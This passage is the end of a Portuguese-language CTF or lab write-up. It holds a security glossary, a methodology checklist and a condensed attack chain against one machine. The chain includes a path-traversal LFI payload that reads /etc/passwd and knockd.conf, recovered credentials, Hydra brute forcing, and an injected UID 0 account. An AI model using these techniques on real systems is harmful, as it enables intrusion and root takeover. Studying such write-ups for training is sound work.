- **UNION-based SQLi** — técnica de SQLi que usa `UNION SELECT` para combinar uma query arbitrária com a query legítima da aplicação, fazendo o resultado malicioso aparecer na mesma resposta.
- **Boolean-based SQLi** — técnica de SQLi onde o atacante infere informação observando se a resposta da aplicação muda (verdadeiro/falso) conforme condições injetadas.
- **LFI (Local File Inclusion)** — falha que permite incluir/ler arquivos arbitrários do servidor através de um parâmetro controlado pelo usuário.
- **Path traversal (`../`)** — técnica de usar `../` num caminho para "subir" diretórios e acessar locais fora da pasta pretendida.
- **Port knocking** — mecanismo de segurança onde uma porta só é liberada por firewall após uma sequência secreta de tentativas de conexão em outras portas.
- **knockd** — daemon Linux que implementa port knocking, lendo a sequência de `/etc/knockd.conf` e manipulando regras de `iptables`.
- **MD5 sem sal** — função de hash que, sem um valor aleatório (salt) por senha, permite ataques de dicionário/rainbow table diretos, já que a mesma senha sempre gera o mesmo hash.
- **Hydra** — ferramenta de bruteforce de credenciais contra diversos serviços de rede (SSH, FTP, HTTP, etc.).
- **sudoers / NOPASSWD** — arquivo de configuração do `sudo`; a flag `NOPASSWD` permite rodar o comando listado como root sem pedir senha.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io) — não aplicável a esta máquina (binário custom, não catalogado).
- **PAM (Pluggable Authentication Modules)** — sistema modular do Linux que controla como autenticação/autorização acontece para serviços como `login` e `sshd`; aqui, bloqueou login SSH por senha de um usuário UID 0.
- **UID 0** — identificador numérico reservado para o usuário `root`; qualquer conta com esse UID tem privilégios totais no sistema, independente do nome de login.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Endpoints mapeados via HTML da própria aplicação (sem necessidade de ferox — app custom pequena)
- [x] Nomes reais dos campos de formulário inspecionados no HTML antes de montar os payloads
- [x] Vetor confirmado no alvo (`curl`) antes de insistir — SQLi, LFI e port knock todos validados com uma prova mínima antes de escalar o ataque
- [x] `sudo -l` como primeiro check pós-shell (nos três usuários da primeira leva, e em `fredf`)
- [x] Pista extra fora do óbvio (`find` no home comprometido) que revelou a senha real do usuário-chave do privesc
- [x] Flags localizadas e lidas (não confiado apenas no nome do arquivo)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → só porta 80
  → SQLi UNION 6 colunas em results.php → hash admin + 2ª base "users"
    → admin:transorbital1 (MD5 quebrado/confirmado) → login manage.php
      → LFI welcome.php?file=../../../../etc/passwd → 17 usuários reais
      → LFI welcome.php?file=../../../../etc/knockd.conf → sequência 7469,8475,9842
        → port knock → porta 22 abre
          → hydra (17 users × 17 senhas SQLi) → chandlerb, joeyt, janitor (sudo -l vazio)
            → find no home de janitor → post-it com 3 senhas novas
              → hydra rodada 2 → fredf:B4-Tru3-001
                → sudo -l fredf → NOPASSWD em /opt/devstuff/dist/test/test (append arbitrário)
                  → injeta hacker:toor (UID 0) em /etc/passwd
                    → ssh fredf + su hacker → root
```
